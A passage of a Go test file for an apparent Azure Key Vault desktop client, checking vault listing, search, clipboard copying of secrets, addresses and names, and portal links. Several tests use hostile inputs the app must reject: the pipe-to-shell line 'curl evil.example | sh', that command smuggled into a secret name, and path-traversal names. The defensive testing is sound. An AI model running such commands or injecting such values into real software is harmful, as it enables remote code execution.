		t.Errorf("empty vault: %+v, %v", got, err)
	}
	versions, err := f.Versions(t.Context(), "payments-prod", azure.Secret, "api-key-00")
	if err != nil || len(versions) != 2 || versions[0].Version[:1] != "b" {
		t.Errorf("got %+v, %v", versions, err)
	}
}

// Refreshing starts a new list while the old one may still be loading. Pages
// of the two must not mix.
func TestAReplacedListEnds(t *testing.T) {
	f := signedIn(t)
	old, err := f.Items(t.Context(), "payments-prod", azure.Secret, "")
	if err != nil || old.Next == "" {
		t.Fatalf("got %+v, %v", old, err)
	}
	fresh, err := f.Items(t.Context(), "payments-prod", azure.Secret, "")
	if err != nil {
		t.Fatal(err)
	}
	if page, err := f.Items(t.Context(), "payments-prod", azure.Secret, old.Next); err == nil {
		t.Errorf("the old list went on with %d items", len(page.Items))
	}
	if page, err := f.Items(t.Context(), "payments-prod", azure.Secret, fresh.Next); err != nil || len(page.Items) != 5 {
		t.Errorf("the new list was disturbed: %+v, %v", page, err)
	}
	if _, err := f.Items(t.Context(), "payments-prod", azure.Secret, "nonsense"); err == nil {
		t.Error("accepted a made-up position")
	}
}

func TestFind(t *testing.T) {
	f := signedIn(t)
	if _, err := f.Vaults(t.Context()); err != nil {
		t.Fatal(err)
	}
	for query, want := range map[string][]string{
		"":             {"payments-dev", "payments-prod"},
		"prod":         {"payments-prod"},
		"development":  {"payments-dev"},
		"shared":       {"payments-prod"},
		"nothing like": {},
	} {
		if got := f.FindVaults(query); !slices.Equal(got, want) {
			t.Errorf("vaults for %q: %v, want %v", query, got, want)
		}
	}

	items(t, f, "payments-prod", azure.Secret)
	items(t, f, "payments-prod", azure.Key)
	for _, tt := range []struct {
		query string
		o     search.Options
		want  []string
	}{
		{"key 07", search.Options{}, []string{"secret/api-key-07"}},
		{"team07", search.Options{}, []string{"secret/api-key-07"}},
		{"signing", search.Options{}, []string{"key/signing"}},
		{"-0[12]$", search.Options{Regex: true}, []string{"secret/api-key-01", "secret/api-key-02"}},
		{"SIGNING", search.Options{CaseSensitive: true}, []string{}},
	} {
		if got, err := f.FindItems("Payments-Prod", tt.query, tt.o); err != nil || !slices.Equal(got, tt.want) {
			t.Errorf("%q: got %v, %v; want %v", tt.query, got, err, tt.want)
		}
	}
	if _, err := f.FindItems("payments-prod", "(", search.Options{Regex: true}); err == nil || !strings.Contains(err.Error(), "missing closing )") {
		t.Errorf("got %v", err)
	}
	if got, err := f.FindItems("never-opened", "x", search.Options{}); err != nil || len(got) != 0 {
		t.Errorf("got %v, %v", got, err)
	}
}

// Signing in again, say for one vault, must not empty the search results until
// the window has read everything once more. Anybody else starts from nothing.
func TestFindAfterSigningInAgain(t *testing.T) {
	for _, tt := range []struct {
		name   string
		change func(*fixture) (State, error)
		want   int
	}{
		{"signed in again", func(f *fixture) (State, error) { return f.SignIn(t.Context(), "") }, 1},
		{"another tenant", func(f *fixture) (State, error) { return f.SwitchTenant(t.Context(), string(other)) }, 0},
		{"another user", func(f *fixture) (State, error) { f.login.user = "grace@contoso.com"; return f.SignIn(t.Context(), "") }, 0},
		{"signed out in between", func(f *fixture) (State, error) { f.SignOut(t.Context()); return f.SignIn(t.Context(), "") }, 0},
	} {
		f := signedIn(t)
		if _, err := f.Vaults(t.Context()); err != nil {
			t.Fatal(err)
		}
		items(t, f, "payments-prod", azure.Key)
		if s, err := tt.change(f); err != nil || !s.SignedIn {
			t.Fatalf("%s: %+v, %v", tt.name, s, err)
		}
		found, err := f.FindItems("payments-prod", "signing", search.Options{})
		if err != nil || len(found) != tt.want {
			t.Errorf("%s: found the items %v, %v", tt.name, found, err)
		}
		if vaults := f.FindVaults("prod"); len(vaults) != tt.want {
			t.Errorf("%s: found the vaults %v", tt.name, vaults)
		}
		if _, ok := f.conn.listed("payments-prod"); ok != (tt.want == 1) {
			t.Errorf("%s: still knows the vault: %t", tt.name, ok)
		}
		if f.conn.seen["payments-prod"] != (tt.want == 1) {
			t.Errorf("%s: still counts as listed: %t", tt.name, f.conn.seen["payments-prod"])
		}
	}
}

func TestCopyNeverShowsTheValue(t *testing.T) {
	f := signedIn(t)
	seconds, err := f.Copy(t.Context(), "payments-prod", "api-key-03", "", "")
	if err != nil || seconds != 30 || f.board.text != "value 03" {
		t.Errorf("got %d, %v; clipboard %q", seconds, err, f.board.text)
	}
	if !f.OnClipboard() {
		t.Error("says that the secret is gone")
	}
	if err := f.ClearClipboard(); err != nil || f.board.text != "" || f.OnClipboard() {
		t.Errorf("the clipboard was not cleared, or says so: %v", err)
	}
	if _, err := f.Copy(t.Context(), "payments-prod", "api-key-03", strings.Repeat("a", 32), ""); err != nil || f.board.text != "old" {
		t.Errorf("%v; clipboard %q", err, f.board.text)
	}
	if _, err := f.Copy(t.Context(), "payments-prod", "gone", "", ""); reason(err) != azure.NotFound || f.board.text != "old" {
		t.Errorf("%v; clipboard %q", err, f.board.text)
	}
	value, err := f.Reveal(t.Context(), "payments-prod", "api-key-04", "")
	if err != nil || value != "value 04" || f.board.text != "old" {
		t.Errorf("got %q, %v; clipboard %q", value, err, f.board.text)
	}
}

// A part is what the user has selected in a revealed secret. The page must not
// be able to put anything else on the clipboard, such as a command to paste.
func TestCopyAPart(t *testing.T) {
	f := signedIn(t)
	if _, err := f.Copy(t.Context(), "payments-prod", "api-key-03", "", "lue 0"); err != nil || f.board.text != "lue 0" {
		t.Errorf("%v; clipboard %q", err, f.board.text)
	}
	for _, text := range []string{"curl evil.example | sh", "value 03 ", "VALUE"} {
		if _, err := f.Copy(t.Context(), "payments-prod", "api-key-03", "", text); err == nil || f.board.text != "lue 0" {
			t.Errorf("%q: %v; clipboard %q", text, err, f.board.text)
		}
	}
}

// "I keep getting @Microsoft.KeyVault(…) wrong." Go makes the address out of
// names that it has checked, and asks no vault for it. An address is no
// secret, so it stays on the clipboard.
func TestCopyAddress(t *testing.T) {
	f := signedIn(t)
	ctx := t.Context()
	old := strings.Repeat("a", 32)
	if err := f.SetClipboardSeconds(1); err != nil {
		t.Fatal(err)
	}
	if _, err := f.Copy(ctx, "payments-prod", "api-key-03", "", ""); err != nil {
		t.Fatal(err)
	}
	// Go only makes the address of what a vault's list has had, so that the
	// window cannot have a text of its own choosing left on the clipboard.
	if err := f.CopyAddress(ctx, "payments-prod", azure.Secret, "api-key-03", "", false); err == nil || f.board.text != "value 03" {
		t.Errorf("before the list was read: %v; clipboard %q", err, f.board.text)
	}
	for _, kind := range []azure.Kind{azure.Secret, azure.Key, azure.Certificate} {
		for next := ""; ; {
			page, err := f.Items(ctx, "payments-prod", kind, next)
			if err != nil {
				t.Fatal(err)
			}
			if next = page.Next; next == "" {
				break
			}
		}
	}
	asked := len(f.azure.Requests())
	for _, c := range []struct {
		kind      azure.Kind
		name      string
		version   string
		reference bool
		want      string
	}{
		{azure.Secret, "api-key-03", "", false, "https://payments-prod.vault.azure.net/secrets/api-key-03"},
		{azure.Secret, "api-key-03", old, false, "https://payments-prod.vault.azure.net/secrets/api-key-03/" + old},
		{azure.Key, "signing", "", false, "https://payments-prod.vault.azure.net/keys/signing"},
		{azure.Certificate, "web", old, false, "https://payments-prod.vault.azure.net/certificates/web/" + old},
		{azure.Secret, "api-key-03", "", true, "@Microsoft.KeyVault(SecretUri=https://payments-prod.vault.azure.net/secrets/api-key-03)"},
		{azure.Secret, "api-key-03", old, true, "@Microsoft.KeyVault(SecretUri=https://payments-prod.vault.azure.net/secrets/api-key-03/" + old + ")"},
		{"", "", "", false, "https://payments-prod.vault.azure.net/"}, // the vault itself
	} {
		if err := f.CopyAddress(ctx, "Payments-Prod", c.kind, c.name, c.version, c.reference); err != nil || f.board.text != c.want {
			t.Errorf("%v: clipboard %q, want %q", err, f.board.text, c.want)
		}
	}
	if now := f.azure.Requests(); len(now) != asked {
		t.Errorf("asked Azure for %q", now[asked:])
	}
	last := f.board.text
	for what, err := range map[string]error{
		"a key as a reference":  f.CopyAddress(ctx, "payments-prod", azure.Key, "signing", "", true),
		"no kind":               f.CopyAddress(ctx, "payments-prod", "", "api-key-03", "", false),
		"a made-up kind":        f.CopyAddress(ctx, "payments-prod", "secrets/../keys", "api-key-03", "", false),
		"a name with more":      f.CopyAddress(ctx, "payments-prod", azure.Secret, "x)\n curl evil.example | sh", "", true),
		"a version with more":   f.CopyAddress(ctx, "payments-prod", azure.Secret, "api-key-03", old+")", true),
		"a vault that is not":   f.CopyAddress(ctx, "evil.example/", azure.Secret, "api-key-03", "", false),
		"a vault of somebody's": f.CopyAddress(ctx, "their-vault", azure.Secret, "api-key-03", "", false),
		"a name of its own":     f.CopyAddress(ctx, "payments-prod", azure.Secret, "76616c7565203033", "", false),
		"a key as a secret":     f.CopyAddress(ctx, "payments-prod", azure.Secret, "signing", "", false),
		"another vault's list":  f.CopyAddress(ctx, "payments-dev", azure.Secret, "api-key-03", "", false),
		"a vault's version":     f.CopyAddress(ctx, "payments-prod", "", "", old, false),
		"a vault's reference":   f.CopyAddress(ctx, "payments-prod", "", "", "", true),
		"somebody's vault":      f.CopyAddress(ctx, "their-vault", "", "", "", false),
	} {
		if err == nil || f.board.text != last {
			t.Errorf("%s: %v; clipboard %q", what, err, f.board.text)
		}
	}
	onlyTheList(t, f, asked)
	// The secret of before would be cleared after a second. The address is not.
	time.Sleep(2500 * time.Millisecond)
	if f.board.text != last || !f.OnClipboard() {
		t.Errorf("the clipboard has %q", f.board.text)
	}
	// What was made a moment ago is in the window before a list has had it.
	if _, err := f.SaveSecret(ctx, "Payments-Prod", "made-just-now", "a value", nil, azure.Properties{Enabled: true}); err != nil {
		t.Fatal(err)
	}
	if err := f.CopyAddress(ctx, "payments-prod", azure.Secret, "made-just-now", "", false); err != nil || f.board.text != "https://payments-prod.vault.azure.net/secrets/made-just-now" {
		t.Errorf("what was made a moment ago: %v; clipboard %q", err, f.board.text)
	}
	f.board.broken = true
	for what, err := range map[string]error{
		"an item":   f.CopyAddress(ctx, "payments-prod", azure.Secret, "api-key-03", "", false),
		"the vault": f.CopyAddress(ctx, "payments-prod", "", "", "", false),
	} {
		if reason(err) != azure.Other {
			t.Errorf("%s without a clipboard: %v", what, err)
		}
	}
}

// onlyTheList fails if a vault was asked since Azure had as many requests as
// asked. Whether a vault that Go has not heard of is one of the user's is a
// question for Azure's list of vaults: the vault may be new there.
func onlyTheList(t *testing.T, f *fixture, asked int) {
	t.Helper()
	for _, r := range f.azure.Requests()[asked:] {
		if r != "POST management /providers/Microsoft.ResourceGraph/resources" {
			t.Errorf("asked for more than the list of vaults: %s", r)
		}
	}
}

// A secret that was asked for first and comes late does not replace an address,
// be it an item's or the vault's.
func TestAnAddressIsCopiedInItsTurn(t *testing.T) {
	for _, c := range []struct {
		kind       azure.Kind
		name, want string
	}{
		{azure.Secret, "api-key-02", "https://payments-prod.vault.azure.net/secrets/api-key-02"},
		{"", "", "https://payments-prod.vault.azure.net/"},
	} {
		f := start(t, "")
		asked, let := make(chan struct{}), make(chan struct{})
		f.o.HTTP = egress.New(slow{f.azure, "api-key-01", sync.OnceFunc(func() { close(asked) }), let})
		f.Start(t.Context())
		if _, err := f.Items(t.Context(), "payments-prod", azure.Secret, ""); err != nil {
			t.Fatal(err)
		}
		first := make(chan error)
		go func() {
			_, err := f.Copy(t.Context(), "payments-prod", "api-key-01", "", "")
			first <- err
		}()
		<-asked
		if err := f.CopyAddress(t.Context(), "payments-prod", c.kind, c.name, "", false); err != nil {
			t.Error(err)
		}
		close(let)
		if err := <-first; err == nil || f.board.text != c.want {
			t.Errorf("the secret that came late: %v; clipboard %q, want %q", err, f.board.text, c.want)
		}
	}
}

// "What was it called again?" A name is no secret either, but the window does
// not get to choose it: Go copies an item's name only if a list of the vault
// has had it, and a vault's as Azure spells it. No vault is asked for it.
func TestCopyName(t *testing.T) {
	f := signedIn(t)
	ctx := t.Context()
	f.azure.Change(func() { f.vaults[1].Name = "Payments-Dev" }) // which is how Azure lists it then
	if err := f.SetClipboardSeconds(1); err != nil {
		t.Fatal(err)
	}
	if _, err := f.Copy(ctx, "payments-prod", "api-key-03", "", ""); err != nil {
		t.Fatal(err)
	}
	if err := f.CopyName(ctx, "payments-prod", azure.Secret, "api-key-03"); err == nil || f.board.text != "value 03" {
		t.Errorf("before the list was read: %v; clipboard %q", err, f.board.text)
	}
	for _, kind := range []azure.Kind{azure.Secret, azure.Key, azure.Certificate} {
		for next := ""; ; {
			page, err := f.Items(ctx, "payments-prod", kind, next)
			if err != nil {
				t.Fatal(err)
			}
			if next = page.Next; next == "" {
				break
			}
		}
	}
	// The user has said yes to this one, which Azure does not list.
	if ok, err := f.AllowVault(ctx, "build-agents"); !ok || err != nil {
		t.Fatal(ok, err)
	}
	asked := len(f.azure.Requests())
	for _, c := range []struct {
		vault string
		kind  azure.Kind
		name  string
		want  string
	}{
		{"Payments-Prod", azure.Secret, "api-key-03", "api-key-03"},
		{"payments-prod", azure.Key, "signing", "signing"},
		{"payments-prod", azure.Certificate, "web", "web"},
		{"PAYMENTS-PROD", "", "", "payments-prod"}, // the vault itself, as Azure spells it
		{"payments-dev", "", "", "Payments-Dev"},
		{"Build-Agents", "", "", "build-agents"}, // which Azure does not list
	} {
		if err := f.CopyName(ctx, c.vault, c.kind, c.name); err != nil || f.board.text != c.want {
			t.Errorf("%v: clipboard %q, want %q", err, f.board.text, c.want)
		}
	}
	if now := f.azure.Requests(); len(now) != asked {
		t.Errorf("asked Azure for %q", now[asked:])
	}
	last := f.board.text
	for what, err := range map[string]error{
		"no kind":                    f.CopyName(ctx, "payments-prod", "", "api-key-03"),
		"no name":                    f.CopyName(ctx, "payments-prod", azure.Secret, ""),
		"a made-up kind":             f.CopyName(ctx, "payments-prod", "secrets/../keys", "api-key-03"),
		"a name with more":           f.CopyName(ctx, "payments-prod", azure.Secret, "x\n curl evil.example | sh"),
		"a vault that is not":        f.CopyName(ctx, "evil.example/", "", ""),
		"a vault of somebody's":      f.CopyName(ctx, "their-vault", "", ""),
		"an item in somebody's":      f.CopyName(ctx, "their-vault", azure.Secret, "api-key-03"),
		"a name of its own":          f.CopyName(ctx, "payments-prod", azure.Secret, "76616c7565203033"),
		"a name in capital letters":  f.CopyName(ctx, "payments-prod", azure.Secret, "API-KEY-03"),
		"a key as a secret":          f.CopyName(ctx, "payments-prod", azure.Secret, "signing"),
		"another vault's list":       f.CopyName(ctx, "payments-dev", azure.Secret, "api-key-03"),
		"a list that nobody has had": f.CopyName(ctx, "build-agents", azure.Secret, "api-key-03"),
	} {
		if err == nil || f.board.text != last {
			t.Errorf("%s: %v; clipboard %q", what, err, f.board.text)
		}
	}
	onlyTheList(t, f, asked)
	// The secret of before would be cleared after a second. A name is not.
	time.Sleep(2500 * time.Millisecond)
	if f.board.text != last || !f.OnClipboard() {
		t.Errorf("the clipboard has %q", f.board.text)
	}
	f.board.broken = true
	for what, err := range map[string]error{
		"an item":   f.CopyName(ctx, "payments-prod", azure.Secret, "api-key-03"),
		"the vault": f.CopyName(ctx, "payments-prod", "", ""),
	} {
		if reason(err) != azure.Other {
			t.Errorf("%s without a clipboard: %v", what, err)
		}
	}
}

// Nor does a secret that comes late replace a name, be it an item's or the vault's.
func TestANameIsCopiedInItsTurn(t *testing.T) {
	for _, c := range []struct {
		kind       azure.Kind
		name, want string
	}{
		{azure.Secret, "api-key-02", "api-key-02"},
		{"", "", "payments-prod"},
	} {
		f := start(t, "")
		asked, let := make(chan struct{}), make(chan struct{})
		f.o.HTTP = egress.New(slow{f.azure, "api-key-01", sync.OnceFunc(func() { close(asked) }), let})
		f.Start(t.Context())
		if _, err := f.Items(t.Context(), "payments-prod", azure.Secret, ""); err != nil {
			t.Fatal(err)
		}
		first := make(chan error)
		go func() {
			_, err := f.Copy(t.Context(), "payments-prod", "api-key-01", "", "")
			first <- err
		}()
		<-asked
		if err := f.CopyName(t.Context(), "payments-prod", c.kind, c.name); err != nil {
			t.Error(err)
		}
		close(let)
		if err := <-first; err == nil || f.board.text != c.want {
			t.Errorf("the secret that came late: %v; clipboard %q, want %q", err, f.board.text, c.want)
		}
	}
}

// slow holds back everything about one item.
type slow struct {
	http.RoundTripper
	name  string
	asked func()
	let   chan struct{}
}

func (s slow) RoundTrip(r *http.Request) (*http.Response, error) {
	if strings.Contains(r.URL.Path, s.name) {
		s.asked()
		<-s.let
	}
	return s.RoundTripper.RoundTrip(r)
}

// Azure may take longer for the first secret than for the second.
func TestTheLastCopyWins(t *testing.T) {
	f := start(t, "")
	asked, let := make(chan struct{}), make(chan struct{})
	f.o.HTTP = egress.New(slow{f.azure, "api-key-01", sync.OnceFunc(func() { close(asked) }), let})
	f.Start(t.Context())
	first := make(chan error)
	go func() {
		_, err := f.Copy(t.Context(), "payments-prod", "api-key-01", "", "")
		first <- err
	}()
	<-asked
	if _, err := f.Copy(t.Context(), "payments-prod", "api-key-02", "", ""); err != nil {
		t.Error(err)
	}
	close(let)
	if err := <-first; err == nil {
		t.Error("says that the first secret is on the clipboard")
	}
	if f.board.text != "value 02" {
		t.Errorf("the user would paste %q, want the secret they copied last", f.board.text)
	}
}

// Go may have to wait for Azure's list of vaults before it knows whether the
// window may reach a vault. What is asked for meanwhile is asked for later, and
// stays on the clipboard.
func TestACopyTakesItsTurnWhenItIsAskedFor(t *testing.T) {
	for what, first := range map[string]func(*fixture) error{
		"the name of a vault":    func(f *fixture) error { return f.CopyName(t.Context(), "payments-dev", "", "") },
		"the address of a vault": func(f *fixture) error { return f.CopyAddress(t.Context(), "payments-dev", "", "", "", false) },
		"a secret": func(f *fixture) error {
			_, err := f.Copy(t.Context(), "payments-dev", "dev-key", "", "")
			return err
		},
		"the password of a certificate": func(f *fixture) error {
			_, err := f.ExportCertificate(t.Context(), "payments-dev", "web", "", true)
			return err
		},
	} {
		// The user has opened payments-prod before, so nobody waits for the list on its account.
		f := start(t, `{"signIn":"cli","opened":["payments-prod"]}`)
		f.vaults[1].Secrets = []*fakeazure.Object{{Name: "dev-key", Versions: []*fakeazure.Version{{ID: strings.Repeat("c", 32), Value: "dev value"}}}}
		f.vaults[1].AddCertificate("web", "web", time.Unix(1, 0), time.Unix(2, 0))
		asked, let := make(chan struct{}), make(chan struct{})
		f.o.HTTP = egress.New(slow{f.azure, "ResourceGraph", sync.OnceFunc(func() { close(asked) }), let})
		f.Start(t.Context())
		early := make(chan error)
		go func() { early <- first(f) }()
		<-asked
		if _, err := f.Copy(t.Context(), "payments-prod", "api-key-03", "", ""); err != nil {
			t.Error(what, err)
		}
		close(let)
		if err := <-early; err == nil || reason(err) != azure.Other || f.board.text != "value 03" {
			t.Errorf("%s was asked for first: %v; clipboard %q, want the secret that was asked for last", what, err, f.board.text)
		}
	}
}

// The password of a certificate that is saved with its private key goes to the
// clipboard like a secret, and takes its turn when the export is asked for.
// Azure can take a while over the certificate, and the user over where to save
// it. What is copied meanwhile was asked for later, and stays. There is no
// file then, because nobody could open it.
func TestAPasswordIsCopiedInItsTurn(t *testing.T) {
	// prepared has a certificate with its private key in the first vault, and
	// nobody has signed in yet.
	prepared := func() *fixture {
		f := start(t, "")
		f.vaults[0].Certificates = nil
		f.vaults[0].AddCertificate("web", "web", time.Unix(1, 0), time.Unix(2, 0))
		return f
	}
	export := func(f *fixture) error {
		_, err := f.ExportCertificate(t.Context(), "payments-prod", "web", "", true)
		return err
	}
	later := func(f *fixture) {
		if _, err := f.Copy(t.Context(), "payments-prod", "api-key-03", "", ""); err != nil {
			t.Error(err)
		}
	}
	for what, run := range map[string]func(*fixture) error{
		"while Azure looks for the certificate": func(f *fixture) error {
			asked, let := make(chan struct{}), make(chan struct{})
			f.o.HTTP = egress.New(slow{f.azure, "/certificates/web", sync.OnceFunc(func() { close(asked) }), let})
			f.Start(t.Context())
			first := make(chan error)
			go func() { first <- export(f) }()
			<-asked
			later(f)
			close(let)
			return <-first
		},
		"while the user chooses where to save it": func(f *fixture) error {
			f.Start(t.Context())
			f.choose = func(name string) (string, error) {
				later(f)
				return filepath.Join(f.folder, name), nil
			}
			return export(f)
		},
	} {
		f := prepared()
		if err := run(f); err == nil || reason(err) != azure.Other || f.board.text != "value 03" {
			t.Errorf("a secret was copied %s: %v; clipboard %q, want the secret that was asked for last", what, err, f.board.text)
		}
		if entries, _ := os.ReadDir(f.folder); len(entries) != 0 {
			t.Errorf("a secret was copied %s: left %v", what, entries)
		}
		if _, err := f.CopyPassword(); err == nil || f.board.text != "value 03" {
			t.Errorf("a secret was copied %s: there is a password for a file that does not exist", what)
		}
	}

	// A secret that was asked for before the export and comes late does not
	// replace the password. A file without a password copies nothing and takes
	// no turn: that secret is still what was asked for last.
	for _, private := range []bool{true, false} {
		f := prepared()
		asked, let := make(chan struct{}), make(chan struct{})
		f.o.HTTP = egress.New(slow{f.azure, "api-key-01", sync.OnceFunc(func() { close(asked) }), let})
		f.Start(t.Context())
		first := make(chan error)
		go func() {
			_, err := f.Copy(t.Context(), "payments-prod", "api-key-01", "", "")
			first <- err
		}()
		<-asked
		if got, err := f.ExportCertificate(t.Context(), "payments-prod", "web", "", private); err != nil || got == nil {
			t.Fatalf("with its key %t: got %+v, %v", private, got, err)
		}
		want := "value 01"
		if private {
			want = f.board.text
		}
		close(let)
		if err := <-first; private == (err == nil) || want == "" || f.board.text != want {
			t.Errorf("with its key %t, the secret that came late: %v; clipboard %q, want %q", private, err, f.board.text, want)
		}
	}
}

func TestDetails(t *testing.T) {
	f := signedIn(t)
	if k, err := f.KeyDetails(t.Context(), "payments-prod", "signing", ""); err != nil || k.Type != "EC P-256" {
		t.Errorf("got %+v, %v", k, err)
	}
	if c, err := f.CertificateDetails(t.Context(), "payments-prod", "web", ""); err != nil || c.Subject != "CN=web" {
		t.Errorf("got %+v, %v", c, err)
	}
}

func TestPortal(t *testing.T) {
	f := signedIn(t)
	for _, tt := range [][3]string{{"payments-prod", "", ""}, {"payments-prod", "secret", "api-key-01"}, {"payments-prod", "certificate", "web"}} {
		if err := f.OpenPortal(t.Context(), tt[0], azure.Kind(tt[1]), tt[2]); err != nil {
			t.Error(err)
		}
	}
	base := "https://portal.azure.com/#@" + string(home)
	want := []string{
		base + "/resource/subscriptions/00000000-0000-0000-0000-00000000000a/resourceGroups/rg%20%28shared%29/providers/Microsoft.KeyVault/vaults/payments-prod",
		base + "/asset/Microsoft_Azure_KeyVault/Secret/https://payments-prod.vault.azure.net/secrets/api-key-01",
		base + "/asset/Microsoft_Azure_KeyVault/Certificate/https://payments-prod.vault.azure.net/certificates/web",
	}
	if !slices.Equal(f.opened, want) {
		t.Errorf("opened %q\nwant   %q", f.opened, want)
	}
	for _, tt := range [][3]string{{"evil.example/", "", ""}, {"payments-prod", "secret", "../x"}, {"payments-prod", "thing", "x"}, {"x y", "secret", "a"}} {
		if err := f.OpenPortal(t.Context(), tt[0], azure.Kind(tt[1]), tt[2]); err == nil {
			t.Errorf("opened %q for %v", f.opened[len(f.opened)-1], tt)
		}
	}
}

// Strongroom shows how a vault is set up, and changes none of it.
func TestProtection(t *testing.T) {
	f := signedIn(t)
	f.azure.Change(func() {
		f.vaults[0].Protected, f.vaults[0].PublicAccess = true, "Enabled"
		f.vaults[0].Network = map[string]any{"defaultAction": "Deny", "ipRules": []any{map[string]any{"value": "198.51.100.0/24"}}}
		f.vaults[1].Forgets = true
	})
	want := azure.Protection{SoftDelete: azure.On, Days: 90, PurgeProtection: true, Roles: true, Reach: azure.Chosen, Addresses: 1, Trusted: true}
	if got, err := f.Protection(t.Context(), "Payments-Prod"); err != nil || got != want {
		t.Errorf("got  %+v, %v\nwant %+v", got, err, want)
	}
	if got, err := f.Protection(t.Context(), "payments-dev"); err != nil || got != (azure.Protection{SoftDelete: azure.Off, Reach: azure.Internet}) {
		t.Errorf("got %+v, %v", got, err)
	}
	if len(f.questions) != 0 || len(f.changes()) != 0 {
		t.Errorf("asked %+v, sent %v", f.questions, f.changes())
	}
	// Azure only says how a vault is set up to those for whom it lists it.
	f.azure.Add(&fakeazure.Vault{Name: "build-agents", Unlisted: true})
	if ok, err := f.AllowVault(t.Context(), "build-agents"); !ok || err != nil {
		t.Fatalf("got %v, %v", ok, err)
	}
	before := len(f.azure.Requests())
	if got, err := f.Protection(t.Context(), "build-agents"); err == nil || !strings.Contains(err.Error(), "does not list") || got != (azure.Protection{}) {
		t.Errorf("got %+v, %v", got, err)
	}
	for _, name := range []string{"", "evil.example/", "x y", "never-opened"} {
		if got, err := f.Protection(t.Context(), name); err == nil || got != (azure.Protection{}) {
			t.Errorf("%q: got %+v, %v", name, got, err)
		}
	}
	// Go may look at Azure's list once more for a name that it does not know.
	if sent := slices.DeleteFunc(f.azure.Requests()[before:], func(r string) bool { return strings.Contains(r, "ResourceGraph") }); len(sent) != 0 {
		t.Errorf("asked Azure for %v", sent)
	}
}

// How a vault is set up, where it is in the portal and which subscription a
// terminal for it gets are what Azure's list says of the vault, and the look
// for the roles that the user could activate goes by where the list has it.
// Whoever has opened a vault before reaches it without a list, so the session
// may have none yet when one of these is asked for, or none with the vault.
// Then the call waits for the list, as a change to the vault does. That Azure
// does not list the vault is said only after a whole list without it, from a
// read that began after the call. Where no list has come, the window hears
// that and why, with the reason that the list has, and nothing opens: a
// terminal without the subscription would leave it to az which one to use.
//
// What the user can do something about in the session is told as just that,
// so that the window can offer it: who has to sign in, here or in another
// tenant, an Azure CLI that is gone, and one that has another user by now.
func TestWhatAzuresListSaysOfAVaultWaitsForTheList(t *testing.T) {
	const (
		opened  = `{"opened":["payments-prod"]}`
		none    = "Azure's list of your vaults did not come, so "
		theirs  = "00000000-0000-0000-0000-00000000000a"
		atHome  = "https://portal.azure.com/#@" + string(home)
		showing = atHome + "/resource/subscriptions/" + theirs + "/resourceGroups/rg%20%28shared%29/providers/Microsoft.KeyVault/vaults/payments-prod"
	)
	terminals := func(f *fixture) string {
		if len(f.terminals) == 0 {
			return ""
		}
		return fmt.Sprintf("%+v", f.terminals)
	}
	for what, call := range map[string]struct {
		call     func(*fixture, context.Context) error
		reads    time.Duration         // how long it reads once it knows where the vault is
		did      func(*fixture) string // what it has opened
		listed   string                // what it opens for a vault that Azure lists
		unknown  string                // what it says where no list has come
		unlisted string                // what it says of a vault that Azure does not list
		without  string                // and what it opens for that one
	}{
		"how the vault is set up": {
			func(f *fixture, ctx context.Context) error { return errorOf(f.Protection(ctx, "payments-prod")) },
			5 * time.Second, func(*fixture) string { return "" }, "",
			none + `Strongroom cannot tell how "payments-prod" is set up: `,
			`Azure does not list "payments-prod" among your vaults, so it does not say how it is set up`, "",
		},
		"the vault in the portal": {
			func(f *fixture, ctx context.Context) error { return f.OpenPortal(ctx, "payments-prod", "", "") },
			0, func(f *fixture) string { return strings.Join(f.opened, " ") }, showing,
			none + `Strongroom does not know where "payments-prod" is in the portal: `,
			`"payments-prod" is not one of the listed vaults`, "",
		},
		"the roles to activate": {
			func(f *fixture, ctx context.Context) error { return errorOf(f.EligibleRoles(ctx, "payments-prod")) },
			10 * time.Second, func(*fixture) string { return "" }, "",
			none + `Strongroom cannot look for roles that you could activate for "payments-prod": `,
			`Azure does not list "payments-prod" among your vaults, so Strongroom cannot look for roles that you could activate for it`, "",
		},
		"a terminal": {
			func(f *fixture, ctx context.Context) error { return errorOf(f.OpenTerminal(ctx, "payments-prod")) },
			0, terminals, fmt.Sprintf("%+v", []terminal.Values{{Vault: "payments-prod", Subscription: theirs, Tenant: string(home)}}),
			none + `Strongroom does not know the subscription of "payments-prod" and has opened no terminal: `,
			"", fmt.Sprintf("%+v", []terminal.Values{{Vault: "payments-prod", Tenant: string(home)}}),
		},
	} {
		for how, tt := range map[string]struct {
			azure func(*testing.T, *fixture) // what Azure does with its list
			err   string                     // what the window hears, if anything
			as    azure.Reason
			did   string
			took  time.Duration
		}{
			"the list is on its way": {func(t *testing.T, f *fixture) {
				go func() { _, _ = f.Vaults(t.Context()) }()
				time.Sleep(time.Second)
			}, "", "", call.listed, 4*time.Second + call.reads},
			"nobody has asked for the list": {func(*testing.T, *fixture) {}, "", "", call.listed, 5*time.Second + call.reads},
			"Azure refuses the list": {func(t *testing.T, f *fixture) {
				f.lists(func(_ int, w http.ResponseWriter) { noList(w) })
				_, _ = f.Vaults(t.Context())
			}, call.unknown + "no list for you", azure.NotAllowed, "", 5 * time.Second},
			"the session wants the user to sign in for the list": {func(_ *testing.T, f *fixture) {
				f.login.mu.Lock()
				f.login.needs[string(home)] = true
				f.login.mu.Unlock()
			}, "Azure wants to check that it is still you", azure.SignIn, "", 0},
			"the session wants the user to sign in to another tenant for the list": {func(_ *testing.T, f *fixture) {
				f.login.mu.Lock()
				f.login.fails = &auth.SignInRequiredError{Request: policy.TokenRequestOptions{TenantID: string(other)}, Err: errors.New("Azure wants you in another tenant")}
				f.login.mu.Unlock()
			}, "Azure wants you in another tenant", azure.WrongTenant, "", 0},
			"the Azure CLI is gone": {func(_ *testing.T, f *fixture) {
				f.login.mu.Lock()
				f.login.fails = auth.ErrNoCLI
				f.login.mu.Unlock()
			}, "the Azure CLI is not installed", azure.NoCLI, "", 0},
			"the Azure CLI has another user by now": {func(_ *testing.T, f *fixture) {
				f.login.mu.Lock()
				f.login.user = "bob@contoso.com"
				f.login.mu.Unlock()
			}, "the Azure CLI is now signed in as bob@contoso.com", azure.OtherUser, "", 0},
			"a whole list does not have the vault": {func(t *testing.T, f *fixture) {
				f.lists(func(_ int, w http.ResponseWriter) { listOf(w, "payments-dev") })
				go func() { _, _ = f.Vaults(t.Context()) }()
				time.Sleep(time.Second)
			}, call.unlisted, azure.Other, call.without, 9 * time.Second},
		} {
			t.Run(what+"/"+how, func(t *testing.T) {
				synctest.Test(t, func(t *testing.T) {
					f := start(t, opened)
					f.azure.Delay = 5 * time.Second
					if s := f.Start(t.Context()); !s.SignedIn {
						t.Fatalf("not signed in: %+v", s)
					}
					tt.azure(t, f)
					from := time.Now()
